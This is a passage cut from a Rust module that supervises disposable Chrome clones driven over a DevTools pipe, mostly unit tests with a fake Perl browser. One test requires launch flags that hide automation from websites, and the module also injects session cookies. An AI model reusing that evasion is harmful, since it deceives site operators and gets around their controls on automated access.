            self.ledger.remove(&clone.mount)?;
        }
        ejected?;
        if stopped {
            Ok(())
        } else {
            Err(CloneError::KillFailed { pid })
        }
    }
}

impl Drop for CloneSupervisor {
    fn drop(&mut self) {
        let clones: Vec<LiveClone> = lock(&self.clones).drain().map(|(_, clone)| clone).collect();
        for clone in clones {
            let _ = self.teardown(clone);
        }
    }
}

pub(crate) fn kill_group_now(pgid: u32) -> bool {
    unsafe { libc::killpg(pgid as libc::pid_t, libc::SIGKILL) };
    let deadline = Instant::now() + KILL_WAIT;
    while group_has_live_members(pgid) {
        if Instant::now() >= deadline {
            return false;
        }
        thread::sleep(Duration::from_millis(20));
    }
    true
}

fn group_has_live_members(pgid: u32) -> bool {
    let Ok(output) = Command::new(PS)
        .args(["-ax", "-o", "pgid=", "-o", "stat="])
        .stderr(Stdio::null())
        .output()
    else {
        return true;
    };
    if !output.status.success() {
        return true;
    }
    String::from_utf8_lossy(&output.stdout).lines().any(|line| {
        let mut fields = line.split_whitespace();
        fields.next().and_then(|value| value.parse::<u32>().ok()) == Some(pgid)
            && fields.next().is_some_and(|state| !state.starts_with('Z'))
    })
}

fn process_group_mentions(pgid: u32, needle: &str) -> bool {
    let Ok(output) = Command::new(PS)
        .args(["-ax", "-ww", "-o", "pgid=", "-o", "command="])
        .stderr(Stdio::null())
        .output()
    else {
        return false;
    };
    output.status.success()
        && String::from_utf8_lossy(&output.stdout).lines().any(|line| {
            let mut fields = line.trim_start().splitn(2, char::is_whitespace);
            fields.next().and_then(|value| value.parse::<u32>().ok()) == Some(pgid)
                && fields.next().is_some_and(|command| command.contains(needle))
        })
}

#[cfg(test)]
impl CloneSupervisor {
    fn profile_dir(&self, clone_id: &str) -> Option<PathBuf> {
        lock(&self.clones)
            .get(clone_id)
            .map(|clone| clone.mount.join(PROFILE_DIR_NAME))
    }

    fn cdp(
        &self,
        clone_id: &str,
        session_id: Option<&str>,
        method: &str,
        params: Value,
    ) -> Result<Value, CloneError> {
        self.pipe(clone_id)?
            .request(session_id, method, params, self.config.call_timeout)
    }

}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use std::io::Cursor;

    struct DirBackend;

    impl VolumeBackend for DirBackend {
        fn create(&self, mount: &Path, _size_mib: u64) -> Result<(), CloneError> {
            create_private_dir(mount)
        }
        fn eject(&self, mount: &Path) -> Result<(), CloneError> {
            remove_leftover(mount)
        }
    }

    struct FailingCreate;

    impl VolumeBackend for FailingCreate {
        fn create(&self, _mount: &Path, _size_mib: u64) -> Result<(), CloneError> {
            Err(CloneError::Volume("no memory for a RAM disk".into()))
        }
        fn eject(&self, mount: &Path) -> Result<(), CloneError> {
            remove_leftover(mount)
        }
    }

    struct FailingEject;

    impl VolumeBackend for FailingEject {
        fn create(&self, mount: &Path, _size_mib: u64) -> Result<(), CloneError> {
            create_private_dir(mount)
        }
        fn eject(&self, _mount: &Path) -> Result<(), CloneError> {
            Err(CloneError::Volume("resource busy".into()))
        }
    }

    const FAKE_BROWSER: &str = r##"#!/usr/bin/perl
use strict;
use warnings;
use JSON::PP;
use File::Basename qw(dirname);

my $mode = '__MODE__';
my $here = dirname($0);
# Probed before this script opens anything of its own, so a freed number
# cannot be reused and misread as inherited.
my $inherited;
if ($mode =~ /^fdcheck:(\d+)$/) {
    $inherited = (-e "/dev/fd/$1") ? 'open' : 'closed';
}
open(my $pidfile, '>', "$here/browser.pid") or exit 2;
print $pidfile $$;
close $pidfile;
if (defined $inherited) {
    open(my $report, '>', "$here/fd.txt") or exit 9;
    print $report $inherited;
    close $report;
}

open(my $in, '<&=', 3) or exit 3;
open(my $out, '>&=', 4) or exit 4;
select((select($out), $| = 1)[0]);

my $profile;
for my $arg (@ARGV) {
    $profile = $1 if $arg =~ /^--user-data-dir=(.*)$/s;
}
if (defined $profile) {
    open(my $log, '>', "$profile/argv.txt") or exit 5;
    print $log "$_\n" for @ARGV;
    close $log;
}
exit 0 if $mode eq 'exit';
if ($mode eq 'helper') {
    my $child = fork();
    exit 6 unless defined $child;
    if ($child == 0) {
        exec('sleep', '300');
        exit 7;
    }
    open(my $helper, '>', "$here/helper.pid") or exit 8;
    print $helper $child;
    close $helper;
}

my $json = JSON::PP->new->canonical;
my @cookies;
my $typed = "";
$/ = "\0";
while (defined(my $raw = <$in>)) {
    chomp $raw;
    next if $mode eq 'silent';
    my $message = $json->decode($raw);
    my $method = $message->{method} // '';
    open(my $calls, '>>', "$here/commands.jsonl") or exit 10;
    print $calls $json->encode($message), "\n";
    close $calls;
    my $result = {};
    if ($method eq 'Browser.getVersion') {
        $result = { product => 'FakeChrome/1.0' };
    } elsif ($method eq 'Target.getTargets') {
        $result = { targetInfos => [{ targetId => 'fixture-page', type => 'page', url => 'about:blank' }] };
    } elsif ($method eq 'Target.createTarget') {
        $result = { targetId => 'fixture-page' };
    } elsif ($method eq 'Target.attachToTarget') {
        $result = { sessionId => 'fixture-session' };
    } elsif ($method eq 'Extensions.loadUnpacked') {
        $result = { id => 'fixture-extension' };
    } elsif ($method eq 'Page.captureScreenshot') {
        $result = { data => 'iVBORw0KGgo=' };
    } elsif ($method eq 'Accessibility.getFullAXTree') {
        $result = { nodes => [{ nodeId => '1', role => { value => 'textField' }, value => { value => $typed } }, { nodeId => '2', role => { value => 'StaticText' }, name => { value => "echo:$typed" } }] };
    } elsif ($method eq 'Input.insertText') {
        $typed = $message->{params}{text};
    } elsif ($method eq 'Runtime.evaluate' && index($message->{params}{expression} // '', '/* bridge-google-signin */') >= 0) {
        $result = { result => { value => (-e "$here/google-rejected" ? JSON::PP::true() : JSON::PP::false()) } };
    } elsif ($method eq 'Runtime.evaluate' && index($message->{params}{expression} // '', 'window.__bridgeRef') >= 0) {
        # read_page's outline, echoing what was typed, so a leak would show.
        $result = { result => { value => "url: https://example.test/\n\n[r1] input:text \"\" value=\"$typed\" \@10,20\n[r2] p \"echo:$typed\" \@10,40" } };
    } elsif ($method eq 'Runtime.evaluate' && index($message->{params}{expression} // '', 'dpr:devicePixelRatio') >= 0) {
        # The screenshot's viewport probe; the title echoes what was typed.
        $result = { result => { value => { w => 800, h => 600, dpr => 1, sx => 0, sy => 0, url => 'https://example.test/', title => "echo:$typed" } } };
    } elsif ($method eq 'Storage.setCookies') {
        push @cookies, @{ $message->{params}{cookies} // [] };
    } elsif ($method eq 'Storage.getCookies') {
        $result = { cookies => [ map { +{ %$_, session => (exists $_->{expires} ? JSON::PP::false() : JSON::PP::true()) } } @cookies ] };
    }
    print $out $json->encode({ id => $message->{id}, result => $result }), "\0";
}
"##;

    fn fake_browser(dir: &Path, mode: &str) -> PathBuf {
        let path = dir.join("fake-browser");
        crate::test_exec::write_executable(&path, FAKE_BROWSER.replace("__MODE__", mode)).unwrap();
        path
    }

    pub(crate) fn synthetic_supervisor(dir: &Path, guarded: bool) -> Arc<CloneSupervisor> {
        CloneSupervisor::with_parts(
            dir.join("ledger.json"), dir.join("mounts"), Box::new(DirBackend),
            CloneConfig { browser: Some(fake_browser(dir, "normal")), guarded, ..CloneConfig::default() },
        )
    }

    struct Harness {
        supervisor: Arc<CloneSupervisor>,
        dir: tempfile::TempDir,
    }

    impl Harness {
        fn new(mode: &str) -> Self {
            Self::with(mode, Box::new(DirBackend), |_| {})
        }

        fn with(
            mode: &str,
            backend: Box<dyn VolumeBackend>,
            tweak: impl FnOnce(&mut CloneConfig),
        ) -> Self {
            let dir = tempfile::tempdir().unwrap();
            let mut config = CloneConfig {
                browser: Some(fake_browser(dir.path(), mode)),
                ready_timeout: Duration::from_secs(10),
                call_timeout: Duration::from_secs(5),
                ..CloneConfig::default()
            };
            tweak(&mut config);
            let supervisor = CloneSupervisor::with_parts(
                dir.path().join("browser-clones.json"),
                dir.path().join("mounts"),
                backend,
                config,
            );
            Self { supervisor, dir }
        }

        fn ledger_path(&self) -> PathBuf {
            self.dir.path().join("browser-clones.json")
        }

        fn mounts(&self) -> PathBuf {
            self.dir.path().join("mounts")
        }

        fn recorded_pid(&self, file: &str) -> u32 {
            let path = self.dir.path().join(file);
            assert!(
                wait_until(3000, || path.exists()),
                "{file} was never written"
            );
            fs::read_to_string(path).unwrap().trim().parse().unwrap()
        }
    }

    fn pid_alive(pid: u32) -> bool {
        unsafe { libc::kill(pid as libc::pid_t, 0) == 0 }
    }

    fn wait_until(limit_ms: u64, mut check: impl FnMut() -> bool) -> bool {
        let started = Instant::now();
        while started.elapsed() < Duration::from_millis(limit_ms) {
            if check() {
                return true;
            }
            thread::sleep(Duration::from_millis(20));
        }
        check()
    }

    fn spawn_sleeper(mount: Option<&Path>) -> Child {
        let mut command = Command::new("perl");
        command.args(["-e", "sleep 300"]);
        if let Some(mount) = mount {
            command
                .arg("--")
                .arg(format!("--user-data-dir={}", mount.display()));
        }
        adapters::configure_process_group(&mut command);
        command
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap()
    }

    struct FakePipe {
        pipe: Arc<CdpPipe>,
        requests: Arc<Mutex<Vec<Value>>>,
        raw: Arc<Mutex<Vec<Vec<u8>>>>,
    }

    fn fake_pipe(mut answer: impl FnMut(&Value) -> Option<Value> + Send + 'static) -> FakePipe {
        let (browser_reads, we_write) = os_pipe().unwrap();
        let (we_read, browser_writes) = os_pipe().unwrap();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let raw = Arc::new(Mutex::new(Vec::new()));
        let (seen, seen_raw) = (Arc::clone(&requests), Arc::clone(&raw));
        thread::spawn(move || {
            let mut reader = BufReader::new(browser_reads);
            let mut writer = browser_writes;
            loop {
                let mut bytes = Vec::new();
                if reader.read_until(0, &mut bytes).unwrap_or(0) == 0 {
                    break;
                }
                lock(&seen_raw).push(bytes.clone());
                bytes.pop();
                let request: Value = serde_json::from_slice(&bytes).unwrap();
                lock(&seen).push(request.clone());
                if let Some(mut reply) = answer(&request) {
                    reply["id"] = request["id"].clone();
                    let mut frame = serde_json::to_vec(&reply).unwrap();
                    frame.push(0);
                    if writer.write_all(&frame).is_err() {
                        break;
                    }
                }
            }
        });
        FakePipe {
            pipe: CdpPipe::start(we_read, we_write),
            requests,
            raw,
        }
    }

    fn cookie_store(session: bool, forget: bool) -> impl FnMut(&Value) -> Option<Value> {
        let mut stored: Vec<Value> = Vec::new();
        move |request| {
            Some(match request["method"].as_str().unwrap_or("") {
                "Storage.setCookies" => {
                    stored.extend(
                        request["params"]["cookies"]
                            .as_array()
                            .cloned()
                            .unwrap_or_default(),
                    );
                    json!({ "result": {} })
                }
                "Storage.getCookies" => {
                    let cookies: Vec<Value> = if forget {
                        Vec::new()
                    } else {
                        stored
                            .iter()
                            .map(|cookie| {
                                let mut cookie = cookie.clone();
                                cookie["session"] = json!(session);
                                cookie
                            })
                            .collect()
                    };
                    json!({ "result": { "cookies": cookies } })
                }
                _ => json!({ "result": {} }),
            })
        }
    }

    fn cookie(name: &str) -> CookieSpec {
        CookieSpec {
            name: name.into(),
            value: "value-1".into(),
            domain: ".example.com".into(),
            path: "/".into(),
            secure: true,
            http_only: true,
            same_site: Some(SameSite::Lax),
        }
    }

    #[test]
    fn launch_args_use_the_pipe_and_the_temp_profile() {
        let args = launch_args(Path::new("/tmp/x/profile"), false);
        assert!(args.contains(&"--remote-debugging-pipe".to_owned()));
        assert!(args.contains(&"--user-data-dir=/tmp/x/profile".to_owned()));
        assert!(validate_launch_args(&args).is_ok());
    }

    #[test]
    fn launch_args_never_ask_for_a_tcp_debugging_port() {
        for headless in [false, true] {
            let args = launch_args(Path::new("/tmp/x/profile"), headless);
            assert!(
                !args
                    .iter()
                    .any(|arg| arg.starts_with("--remote-debugging-port")),
                "{args:?}"
            );
            assert!(
                !args
                    .iter()
                    .any(|arg| arg.starts_with("--remote-debugging-address")),
                "{args:?}"
            );
        }
    }

    #[test]
    fn the_guard_refuses_a_port_flag_before_any_launch() {
        for flag in ["--remote-debugging-port=9222", "--remote-debugging-port"] {
            let mut args = launch_args(Path::new("/tmp/x/profile"), false);
            args.push(flag.to_owned());
            assert!(
                matches!(validate_launch_args(&args), Err(CloneError::Launch(_))),
                "{flag}"
            );
        }
        let mut no_pipe = launch_args(Path::new("/tmp/x/profile"), false);
        no_pipe.retain(|arg| arg != PIPE_FLAG);
        assert!(validate_launch_args(&no_pipe).is_err());
    }

    #[test]
    fn headless_is_opt_in() {
        let headed = launch_args(Path::new("/tmp/p"), false);
        let headless = launch_args(Path::new("/tmp/p"), true);
        assert!(!headed.iter().any(|arg| arg.starts_with("--headless")));
        assert!(headless.contains(&"--headless=new".to_owned()));
        assert!(!CloneConfig::default().headless);
    }

    #[test]
    fn launch_args_keep_normal_chrome_navigator_behavior() {
        for headless in [false, true] {
            let args = launch_args(Path::new("/tmp/p"), headless);
            assert!(args.contains(&"--disable-blink-features=AutomationControlled".to_owned()));
            assert!(!args.iter().any(|arg| {
                matches!(arg.split('=').next(), Some("--enable-automation" | "--test-type" | "--user-agent"))
            }));
        }
    }

    #[test]
    fn automation_switches_are_refused_before_launch() {
        for flag in ["--enable-automation", "--enable-automation=true", "--test-type", "--test-type=webdriver"] {
            let mut args = launch_args(Path::new("/tmp/p"), false);
            args.push(flag.to_owned());
            assert!(matches!(validate_launch_args(&args), Err(CloneError::Launch(_))), "{flag}");
        }
    }

    #[test]
    fn launch_args_avoid_the_keychain_and_first_run_ui() {
        let args = launch_args(Path::new("/tmp/p"), false);
        assert!(args.contains(&"--use-mock-keychain".to_owned()));
        assert!(args.contains(&"--no-first-run".to_owned()));
    }

    #[test]
    fn launch_args_cap_the_disk_cache_below_the_ram_disk() {
        let args = launch_args(Path::new("/tmp/p"), false);
        let cap = args
            .iter()
            .find_map(|arg| arg.strip_prefix("--disk-cache-size="))
            .and_then(|value| value.parse::<u64>().ok())
            .expect("a disk cache cap is passed");
        assert!(cap < DEFAULT_RAM_DISK_MIB * 1024 * 1024 / 2, "cap {cap} leaves no room");
    }

    #[test]
    fn requests_are_nul_terminated_json_and_replies_are_returned() {
        let fake = fake_pipe(|_| Some(json!({ "result": { "ok": true } })));
        let result = fake
            .pipe
            .call("Page.enable", json!({ "a": 1 }), Duration::from_secs(2))
            .unwrap();
        assert_eq!(result, json!({ "ok": true }));
        let raw = lock(&fake.raw);
        assert_eq!(raw[0].last(), Some(&0));
        let requests = lock(&fake.requests);
        assert_eq!(requests[0]["method"], "Page.enable");
        assert_eq!(requests[0]["params"], json!({ "a": 1 }));
        assert!(requests[0]["id"].is_u64());
    }

    #[test]
    fn a_cdp_error_becomes_a_typed_error() {
        let fake = fake_pipe(|_| {
            Some(json!({ "error": { "code": -32000, "message": "nope" } }))
        });
        let error = fake
            .pipe
            .call("Page.enable", json!({}), Duration::from_secs(2))
            .unwrap_err();
        match error {
            CloneError::Cdp { method, message } => {
                assert_eq!(method, "Page.enable");
                assert_eq!(message, "nope");
            }
            other => panic!("expected a CDP error, got {other:?}"),
        }
    }

    #[test]
    fn a_silent_browser_times_out_and_frees_the_slot() {
        let fake = fake_pipe(|_| None);
        let started = Instant::now();
        let error = fake
            .pipe
            .call("Page.enable", json!({}), Duration::from_millis(150))
            .unwrap_err();
        assert!(matches!(error, CloneError::Timeout { .. }), "{error:?}");
        assert!(started.elapsed() < Duration::from_secs(3));
        assert!(lock(&fake.pipe.pending).is_empty());
    }

    #[test]
    fn a_dead_browser_fails_in_flight_and_later_calls() {
        let (browser_reads, we_write) = os_pipe().unwrap();
        let (we_read, browser_writes) = os_pipe().unwrap();
        let pipe = CdpPipe::start(we_read, we_write);
        let inflight = {
            let pipe = Arc::clone(&pipe);
            thread::spawn(move || pipe.call("Page.enable", json!({}), Duration::from_secs(10)))
        };
        thread::sleep(Duration::from_millis(100));
        drop(browser_writes);
        drop(browser_reads);
        assert!(matches!(
            inflight.join().unwrap(),
            Err(CloneError::BrowserExited)
        ));
        assert!(wait_until(2000, || pipe.is_closed()));
        assert!(matches!(
            pipe.call("Page.enable", json!({}), Duration::from_secs(1)),
            Err(CloneError::BrowserExited)
        ));
    }

    #[test]
    fn frames_are_bounded_and_split_on_nul() {
        let mut two = Cursor::new(b"one\0two\0".to_vec());
        assert_eq!(read_frame(&mut two, 16).unwrap(), Some(b"one".to_vec()));
        assert_eq!(read_frame(&mut two, 16).unwrap(), Some(b"two".to_vec()));
        assert_eq!(read_frame(&mut two, 16).unwrap(), None);

        let mut oversized = Cursor::new(vec![b'x'; 64]);
        assert_eq!(
            read_frame(&mut oversized, 16).unwrap_err().kind(),
            io::ErrorKind::InvalidData
        );
        let mut torn = Cursor::new(b"half".to_vec());
        assert_eq!(read_frame(&mut torn, 16).unwrap(), None);
    }

    #[test]
    fn cookies_are_sent_without_an_expiry() {
        let fake = fake_pipe(cookie_store(true, false));
        load_session_over(&fake.pipe, &[cookie("sid")], Duration::from_secs(2)).unwrap();
        let requests = lock(&fake.requests);
        assert_eq!(requests[0]["method"], "Storage.setCookies");
        assert_eq!(requests[1]["method"], "Storage.getCookies");
        let sent = requests[0]["params"]["cookies"][0].as_object().unwrap();
        let mut keys: Vec<&str> = sent.keys().map(String::as_str).collect();
        keys.sort_unstable();
        assert_eq!(
            keys,
            ["domain", "httpOnly", "name", "path", "sameSite", "secure", "value"]
        );
        assert_eq!(sent["httpOnly"], true);
        assert_eq!(sent["sameSite"], "Lax");
    }

    #[test]
    fn an_empty_path_defaults_to_root() {
        let mut spec = cookie("sid");
        spec.path = String::new();
        assert_eq!(spec.to_cdp()["path"], "/");
        assert!(spec.validate().is_ok());
    }

    #[test]
    fn cookie_debug_output_hides_the_value() {
        let mut spec = cookie("sid");
        spec.value = "hunter2-do-not-log".into();
        let rendered = format!("{spec:?} {:?}", vec![spec.clone()]);
        assert!(!rendered.contains("hunter2-do-not-log"), "{rendered}");
        assert!(rendered.contains("sid"));
    }

    #[test]
    fn invalid_cookies_fail_before_anything_is_sent() {
        let fake = fake_pipe(cookie_store(true, false));
        let mut cases = Vec::new();
        let mut empty_name = cookie("sid");
        empty_name.name = String::new();
        cases.push(empty_name);
        let mut empty_domain = cookie("sid");
        empty_domain.domain = String::new();
        cases.push(empty_domain);
        let mut relative_path = cookie("sid");
        relative_path.path = "app".into();
        cases.push(relative_path);
        let mut none_insecure = cookie("sid");
        none_insecure.same_site = Some(SameSite::None);
        none_insecure.secure = false;
        cases.push(none_insecure);
        let mut newline_value = cookie("sid");
        newline_value.value = "a\r\nb".into();
        cases.push(newline_value);

        for case in cases {
            let error = load_session_over(&fake.pipe, &[case.clone()], Duration::from_secs(1))
                .unwrap_err();
            assert!(matches!(error, CloneError::InvalidCookie(_)), "{case:?}");
        }
        thread::sleep(Duration::from_millis(50));
        assert!(lock(&fake.requests).is_empty());
    }

    #[test]
    fn a_cookie_read_back_as_persistent_fails_closed() {
        let fake = fake_pipe(cookie_store(false, false));
        let error =
            load_session_over(&fake.pipe, &[cookie("sid")], Duration::from_secs(2)).unwrap_err();
        assert!(
            matches!(&error, CloneError::CookieNotSession { name } if name == "sid"),
            "{error:?}"
        );
    }

    #[test]
    fn a_cookie_the_browser_dropped_fails_closed() {
        let fake = fake_pipe(cookie_store(true, true));
        let error =
            load_session_over(&fake.pipe, &[cookie("sid")], Duration::from_secs(2)).unwrap_err();
        assert!(
            matches!(&error, CloneError::CookieRejected { name } if name == "sid"),
            "{error:?}"
        );
    }

    #[test]
    fn loading_into_an_unknown_clone_is_a_typed_error() {
        let harness = Harness::new("normal");
        let error = harness
            .supervisor
            .load_session("nope", vec![cookie("sid")])
            .unwrap_err();
        assert!(matches!(error, CloneError::UnknownClone(id) if id == "nope"));
    }

    #[test]
    fn the_browser_inherits_no_descriptor_beyond_the_pipe() {
        let leaked = unsafe { libc::fcntl(0, libc::F_DUPFD, 200) };
        assert!(leaked >= 200, "could not open the test descriptor");
        let harness = Harness::new(&format!("fdcheck:{leaked}"));
        let info = harness.supervisor.spawn_clone().unwrap();
        let report = harness.dir.path().join("fd.txt");
        assert!(wait_until(3000, || report.exists()), "the fake browser never reported");
        let seen = fs::read_to_string(&report).unwrap();
        harness.supervisor.destroy(&info.id).unwrap();
        unsafe { libc::close(leaked) };
        assert_eq!(seen, "closed", "the browser inherited descriptor {leaked}");
    }

    #[test]
    fn spawn_returns_a_ready_clone_and_the_child_got_the_pipe_and_no_port() {
        let harness = Harness::new("normal");
        let info = harness.supervisor.spawn_clone().unwrap();
        assert_eq!(info.product, "FakeChrome/1.0");
        assert!(pid_alive(info.pid));
        assert_eq!(info.pid, harness.recorded_pid("browser.pid"));
        assert_eq!(info.mount.parent(), Some(harness.mounts().as_path()));
        assert!(info.mount.is_dir());

        let argv = fs::read_to_string(info.mount.join("profile/argv.txt")).unwrap();
        let received: Vec<&str> = argv.lines().collect();
        assert!(received.contains(&"--remote-debugging-pipe"), "{received:?}");
        assert!(
            !received
                .iter()
                .any(|arg| arg.starts_with("--remote-debugging-port")),
            "{received:?}"
        );
        assert!(received
            .iter()
            .any(|arg| *arg == format!("--user-data-dir={}", info.mount.join("profile").display())));

        harness.supervisor.destroy(&info.id).unwrap();
    }

    #[test]
    fn a_browser_that_never_answers_is_a_typed_error_and_leaves_nothing() {
        let harness = Harness::with("silent", Box::new(DirBackend), |config| {
            config.ready_timeout = Duration::from_millis(1500);
        });
        let started = Instant::now();
        let error = harness.supervisor.spawn_clone().unwrap_err();
        assert!(matches!(error, CloneError::NotReady { .. }), "{error:?}");
        assert!(started.elapsed() < Duration::from_secs(5));

        let pid = harness.recorded_pid("browser.pid");
        assert!(wait_until(3000, || !pid_alive(pid)));
        assert!(!harness.ledger_path().exists());
        assert_eq!(fs::read_dir(harness.mounts()).unwrap().count(), 0);
    }

    #[test]
    fn a_browser_that_exits_at_once_is_a_typed_error_and_leaves_nothing() {
        let harness = Harness::new("exit");
        let error = harness.supervisor.spawn_clone().unwrap_err();
        assert!(matches!(error, CloneError::BrowserExited), "{error:?}");
        assert!(!harness.ledger_path().exists());
        assert_eq!(fs::read_dir(harness.mounts()).unwrap().count(), 0);
    }

    #[test]
    fn no_browser_is_a_typed_error_and_creates_nothing() {
        let harness = Harness::with("normal", Box::new(DirBackend), |config| {
            config.browser = None;
            config.search_paths = Some(vec![PathBuf::from("/nonexistent/browser")]);
        });
        let error = harness.supervisor.spawn_clone().unwrap_err();
        assert!(matches!(error, CloneError::NoBrowser), "{error:?}");
        assert!(!harness.ledger_path().exists());
        assert!(!harness.mounts().exists());
    }

    #[test]
    fn destroy_kills_the_child_and_removes_the_mount() {
        let harness = Harness::new("normal");
        let info = harness.supervisor.spawn_clone().unwrap();
        assert!(info.mount.exists());
        assert!(harness.ledger_path().exists());

        harness.supervisor.destroy(&info.id).unwrap();

        assert!(wait_until(3000, || !pid_alive(info.pid)));
        assert!(!info.mount.exists());
        assert!(!harness.ledger_path().exists());
        assert!(matches!(
            harness.supervisor.destroy(&info.id),
            Err(CloneError::UnknownClone(_))
        ));
    }

    #[test]
    fn destroy_reaches_helper_processes_in_the_group() {
        let harness = Harness::new("helper");
        let info = harness.supervisor.spawn_clone().unwrap();
        let helper = harness.recorded_pid("helper.pid");
        assert!(pid_alive(helper));

        harness.supervisor.destroy(&info.id).unwrap();

        assert!(wait_until(3000, || !pid_alive(helper)), "helper survived");
    }

    #[test]
    fn the_ledger_holds_only_a_pid_and_a_mount() {
        let harness = Harness::new("normal");
        let info = harness.supervisor.spawn_clone().unwrap();
        let mut secret = cookie("ledger_probe_cookie");
        secret.value = "s3cr3t-marker-value".into();
        harness
            .supervisor
            .load_session(&info.id, vec![secret])
            .unwrap();

        let text = fs::read_to_string(harness.ledger_path()).unwrap();
        let records: Vec<Value> = serde_json::from_str(&text).unwrap();
        assert_eq!(records.len(), 1);
        let mut keys: Vec<&str> = records[0]
            .as_object()
            .unwrap()
            .keys()
            .map(String::as_str)
            .collect();
        keys.sort_unstable();
        assert_eq!(keys, ["mount", "pid"]);
        assert_eq!(records[0]["pid"], info.pid);
        assert!(!text.contains("s3cr3t-marker-value"));
        assert!(!text.contains("ledger_probe_cookie"));

        harness.supervisor.destroy(&info.id).unwrap();
    }

    #[test]
    fn dropping_the_supervisor_destroys_live_clones() {
        let harness = Harness::new("normal");
        let info = harness.supervisor.spawn_clone().unwrap();
        let Harness { supervisor, dir } = harness;
        drop(supervisor);

        assert!(wait_until(3000, || !pid_alive(info.pid)));
        assert!(!info.mount.exists());
        drop(dir);
    }

    #[test]
    fn a_failed_volume_create_leaves_nothing() {
        let harness = Harness::with("normal", Box::new(FailingCreate), |_| {});
        let error = harness.supervisor.spawn_clone().unwrap_err();
        assert!(matches!(error, CloneError::Volume(_)), "{error:?}");
        assert!(!harness.ledger_path().exists());
        assert_eq!(fs::read_dir(harness.mounts()).unwrap().count(), 0);
    }

    fn write_ledger(path: &Path, records: Value) {
        fs::write(path, serde_json::to_vec(&records).unwrap()).unwrap();
    }

    fn fresh_supervisor(dir: &Path, backend: Box<dyn VolumeBackend>) -> Arc<CloneSupervisor> {
        CloneSupervisor::with_parts(
            dir.join("browser-clones.json"),
            dir.join("mounts"),
            backend,
            CloneConfig::default(),
        )
    }

    #[test]
    fn a_recorded_orphan_is_killed_and_its_volume_ejected() {
        let dir = tempfile::tempdir().unwrap();
        let mount = dir.path().join("mounts/orphan0001");
        fs::create_dir_all(&mount).unwrap();
        fs::write(mount.join("session-data"), b"x").unwrap();
        let mut orphan = spawn_sleeper(Some(&mount));
        let ledger = dir.path().join("browser-clones.json");
        write_ledger(&ledger, json!([{ "pid": orphan.id(), "mount": mount }]));

        let report = fresh_supervisor(dir.path(), Box::new(DirBackend)).sweep_orphans();

        assert_eq!(report.killed, vec![orphan.id()]);
        assert_eq!(report.ejected, vec![mount.clone()]);
        assert!(orphan.try_wait().unwrap().is_some(), "orphan still running");
        assert!(!mount.exists());
        assert!(!ledger.exists());
    }

    #[test]
    fn a_recycled_pid_is_left_alone_but_the_volume_is_still_ejected() {
        let dir = tempfile::tempdir().unwrap();
        let mount = dir.path().join("mounts/orphan0002");
        fs::create_dir_all(&mount).unwrap();
        let mut bystander = spawn_sleeper(None);
        let ledger = dir.path().join("browser-clones.json");
        write_ledger(&ledger, json!([{ "pid": bystander.id(), "mount": mount }]));

        let report = fresh_supervisor(dir.path(), Box::new(DirBackend)).sweep_orphans();

        assert!(report.killed.is_empty());
        assert_eq!(report.ejected, vec![mount.clone()]);
        assert!(
            bystander.try_wait().unwrap().is_none(),
            "an unrelated process was killed"
        );
        assert!(!mount.exists());
        assert!(!ledger.exists());
        let _ = bystander.kill();
        let _ = bystander.wait();
    }

    #[test]
    fn a_volume_only_record_is_ejected() {
        let dir = tempfile::tempdir().unwrap();
        let mount = dir.path().join("mounts/orphan0003");
        fs::create_dir_all(&mount).unwrap();
        let ledger = dir.path().join("browser-clones.json");
        write_ledger(&ledger, json!([{ "pid": null, "mount": mount }]));

        let report = fresh_supervisor(dir.path(), Box::new(DirBackend)).sweep_orphans();

        assert!(report.killed.is_empty());
        assert_eq!(report.ejected, vec![mount.clone()]);
        assert!(!mount.exists());
        assert!(!ledger.exists());
    }

    #[test]
    fn a_tampered_record_cannot_reach_outside_the_mounts_dir() {
        let dir = tempfile::tempdir().unwrap();
        let outside = dir.path().join("outside");
        fs::create_dir_all(&outside).unwrap();
        fs::write(outside.join("keep"), b"x").unwrap();
        let ledger = dir.path().join("browser-clones.json");
        write_ledger(&ledger, json!([{ "pid": null, "mount": outside }]));

        let report = fresh_supervisor(dir.path(), Box::new(DirBackend)).sweep_orphans();

        assert_eq!(report.rejected, vec![outside.clone()]);
        assert!(report.ejected.is_empty());
        assert!(outside.join("keep").exists());
        assert!(!ledger.exists());
    }

    #[test]
    fn a_failed_eject_keeps_the_record_for_the_next_boot() {
        let dir = tempfile::tempdir().unwrap();
        let mount = dir.path().join("mounts/orphan0004");
        fs::create_dir_all(&mount).unwrap();
        let ledger = dir.path().join("browser-clones.json");
        write_ledger(&ledger, json!([{ "pid": null, "mount": mount }]));

        let report = fresh_supervisor(dir.path(), Box::new(FailingEject)).sweep_orphans();

        assert_eq!(report.failed.len(), 1);
        assert_eq!(report.failed[0].0, mount);
        assert!(report.ejected.is_empty());
        let kept: Vec<Value> = serde_json::from_slice(&fs::read(&ledger).unwrap()).unwrap();
        assert_eq!(kept.len(), 1);
    }

    #[test]
    fn sweeping_without_a_ledger_does_nothing() {
        let dir = tempfile::tempdir().unwrap();
        let report = fresh_supervisor(dir.path(), Box::new(DirBackend)).sweep_orphans();
        assert_eq!(report, SweepReport::default());
        assert!(!dir.path().join("browser-clones.json").exists());
        assert!(!dir.path().join("mounts").exists());
    }

    #[test]
    fn a_running_clone_of_this_process_is_not_swept() {
        let harness = Harness::new("normal");
        let info = harness.supervisor.spawn_clone().unwrap();

        let report = harness.supervisor.sweep_orphans();

        assert!(report.is_empty(), "{report:?}");
        assert!(pid_alive(info.pid));
        assert!(info.mount.exists());
        harness.supervisor.destroy(&info.id).unwrap();
    }

    mod live {
        use super::*;
        use std::net::TcpListener;

        fn live_browser() -> Option<PathBuf> {
            if std::env::var("BRIDGE_CLONE_LIVE").as_deref() != Ok("1") {
                eprintln!("skipping live clone test: BRIDGE_CLONE_LIVE is not 1");
                return None;
            }
            let browser = CloneConfig::from_env().browser.or_else(discover_browser);
            if browser.is_none() {
                eprintln!("skipping live clone test: no Chrome, Brave, or Chrome for Testing");
            }
            browser
        }

        fn serve_blank_page() -> u16 {
            let listener = TcpListener::bind("127.0.0.1:0").unwrap();
            let port = listener.local_addr().unwrap().port();
            thread::spawn(move || {
                for stream in listener.incoming() {
                    let Ok(mut stream) = stream else { break };
                    let mut buffer = [0u8; 2048];
                    let _ = stream.read(&mut buffer);
                    let body = "<html><body>ok</body></html>";
                    let _ = write!(
                        stream,
